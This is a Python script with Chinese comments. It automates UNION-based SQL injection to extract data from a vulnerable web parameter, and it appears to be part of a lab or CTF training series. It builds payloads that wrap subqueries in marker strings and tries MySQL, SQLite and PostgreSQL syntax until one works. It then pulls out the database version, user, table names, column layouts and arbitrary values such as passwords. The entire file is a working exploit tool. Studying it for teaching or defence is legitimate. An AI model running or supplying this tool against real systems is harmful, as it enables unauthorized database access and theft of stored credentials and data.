#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import os, sys
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from sqli_common import *
"""
UNION 取数据 —— 列找到了，现在把库里的东西搬出来
------------------------------------------------------------------
核心动作只有一句：把某个填充列换成 (SELECT 你要的东西)。
难点不在语法，在"包一层标记"：页面里全是 HTML，不夹两个 ~ 就分不清哪个是数据。
concat 是 MySQL 的写法（0x7e 就是 ~），|| 是 SQLite / PostgreSQL 的写法。
本脚本会两种都试，哪种不报错就用哪种。
"""
import argparse, re, urllib.parse

QE = {
    "version":  ["version()", "sqlite_version()", "@@version"],
    "db":       ["database()", "current_database()", "db_name()", "'main'"],
    "user":     ["user()", "current_user", "system_user", "'sqlite'"],
    "tables":   ["(SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database())",
                 "(SELECT group_concat(name) FROM sqlite_master WHERE type='table' AND name NOT LIKE 'sqlite_%')",
                 "(SELECT string_agg(tablename,',') FROM pg_tables WHERE schemaname='public')"],
    "columns":  ["(SELECT group_concat(column_name) FROM information_schema.columns WHERE table_name='{table}')",
                 "(SELECT group_concat(name) FROM pragma_table_info('{table}'))",
                 "(SELECT group_concat(sql) FROM sqlite_master WHERE type='table' AND name='{table}')"],
}

def build(url, key, orig, payload, comment, quote, empty_left=False):
    return build_inject_url(url, key, orig, payload, comment, quote, empty_left=empty_left)

def wraps(expr):
    """三种包裹写法，按"最可能先成功"排序。返回 (名字, 包裹后的表达式)"""
    return [
        ("concat", "concat(0x7e,(%s),0x7e)" % expr),
        ("pipe",   "('~'||(%s)||'~')" % expr),
        ("bare",   "(%s)" % expr),
    ]

def pick(text, left="~", right="~"):
    """从响应里掏出两个标记之间的内容"""
    if not text:
        return None
    i = text.find(left)
    if i < 0:
        return None
    j = text.find(right, i + len(left))
    if j < 0:
        return None
    return text[i + len(left):j]

def main():
    ap = argparse.ArgumentParser(
        description="UNION 取数据：把回显列换成子查询，抽出数据库版本/库名/表名/任意数据。",
        epilog="例：python 02_union/union_extract.py --url \"http://lab/vuln/get?id=1\" --param id --cols 3 --quote \"\" --what tables")
    ap.add_argument("--url", required=True, help="目标 URL（带参数）")
    ap.add_argument("--param", help="注入参数名，默认第一个参数")
    ap.add_argument("--cols", type=int, default=3, help="页面列数，默认 3（不确定就先跑 orderby_probe.py）")
    ap.add_argument("--pos", type=int, default=1, help="用第几列做出口（默认第 1 列），必须是从 union_probe 得到的回显列")
    ap.add_argument("--what", default="version",
                    choices=["version", "db", "user", "tables", "columns", "data"],
                    help="要取什么：version 版本 / db 库名 / user 当前用户 / tables 所有表 / columns 表结构(需 --table) / data 自定义(需 --sql)")
    ap.add_argument("--sql", help="--what data 时的子查询，例如 \"(SELECT flag FROM users LIMIT 1)\"")
    ap.add_argument("--table", help="--what columns 时的表名；--what data 配 --column 时也用它")
    ap.add_argument("--column", help="--what data 时直接取某列：配 --table 使用，如 --table secrets --column password")
    ap.add_argument("--quote", default="'", help="闭合引号，数字型传空字符串")
    ap.add_argument("--comment", default="-- -", help="注释符，默认 -- -")
    ap.add_argument("--base", help="参数原始值，默认取 URL 里的")
    ap.add_argument("--header", action="append", help="附加请求头")
    ap.add_argument("--cookie", help="Cookie")
    ap.add_argument("--timeout", type=float, default=10, help="超时秒数")
    ap.add_argument("--json", action="store_true", help="输出 JSON")
    a = ap.parse_args()

    hd = parse_cli_headers(a.header, a.cookie)

    u = urllib.parse.urlparse(a.url)
    qs = urllib.parse.parse_qs(u.query, keep_blank_values=True)
    key = a.param or (list(qs)[0] if qs else None)
    if not key:
        die("URL 没有参数，用 --param 指定")
    orig = a.base or (qs.get(key, ["1"])[0] if qs.get(key) else "1")

    if a.what == "data":
        if a.sql:
            exprs = [a.sql if a.sql.strip().startswith("(") else "(" + a.sql.strip() + ")"]
        elif a.table and a.column:
            import re as _re
            if not _re.fullmatch(r"[A-Za-z0-9_.]+", a.table) or not _re.fullmatch(r"[A-Za-z0-9_]+", a.column):
                die("--table / --column 只允许字母、数字、下划线和点（表名）；复杂子查询请用 --sql")
            exprs = ["(SELECT %s FROM %s LIMIT 1)" % (a.column, a.table)]
        else:
            die("--what data 需要 --sql，或提供 --table + --column（例如 --table secrets --column flag）")
    elif a.what == "columns":
        if not a.table:
            die("--what columns 必须配 --table，比如 --table users")
        exprs = [x.format(table=a.table) for x in QE["columns"]]
    else:
        exprs = QE[a.what]

    base = http(a.url, headers=hd, timeout=a.timeout, retries=1)
    if base.status == 0:
        die("连不上服务器，先确认服务在跑")

    fillers = ["NULL"] * a.cols
    got = None
    # 先让原查询为空（empty_left），防止 LIMIT 0,1/fetchone 先取走原记录、UNION 行根本看不到；
    # 若服务器不吃 AND 1=2 再退回普通写法。
    for empty_left in (True, False):
        for expr in exprs:
            for wname, w in wraps(expr):
                cols = list(fillers)
                cols[a.pos - 1] = w
                pl = " UNION SELECT " + ",".join(cols)
                r = http(build(a.url, key, orig, pl, a.comment, a.quote, empty_left=empty_left),
                         headers=hd, timeout=a.timeout, retries=1)
                if r.status == 0 or r.status >= 500 or is_db_error(r.text):
                    continue
                v = pick(r.text or "")
                if v is None:
                    continue
                got = {"expr": expr, "wrap": wname, "value": v, "len": r.length,
                       "empty_left": empty_left}
                break
            if got:
                break
        if got:
            break

    # SQLite 最后一条 columns 查询吐的是 CREATE TABLE 文本，拆成干净列名
    if got and a.what == "columns" and "CREATE TABLE" in got["value"].upper():
        cols = sqlite_ddl_columns(got["value"])
        if cols:
            got["value"] = ",".join(cols)
            got["parsed_from_ddl"] = True
    if got and a.what == "tables":
        parts = [t for t in got["value"].split(",") if t and not t.startswith("sqlite_")]
        got["value"] = ",".join(parts)

    if not got:
        bad("三种包裹写法都没取出东西。逐条排查：")
        print("    1) --pos 是不是回显列？（先跑 union_probe.py 确认）")
        print("    2) 列数对不对？（orderby_probe.py）")
        print("    3) 子查询里的表名/字段名拼错了吗？")
        print("    4) 该列是不是数字型、塞字符串被拒？换个 --pos")
        sys.exit(1)

    if a.json:
        json_out({"url": a.url, "what": a.what, "columns": a.cols, "pos": a.pos, **got})
        return

    print()
    ok("取到了（包裹方式 %s）：" % got["wrap"])
    print()
    print("    " + _fmt(got["value"]))
    print()
    if a.what == "tables" and "," in got["value"]:
        info("表名已用逗号拼在一起。看结构：--what columns --table <表名>")

def _fmt(v):
    v = v.strip()
    if not v:
        return "(空)"
    parts = [x for x in re.split(r"[,\s]+", v) if x]
    if len(parts) > 3:
        return "\n    ".join(", ".join(parts[i:i + 4]) for i in range(0, len(parts), 4))
    return v

if __name__ == "__main__":
    main()
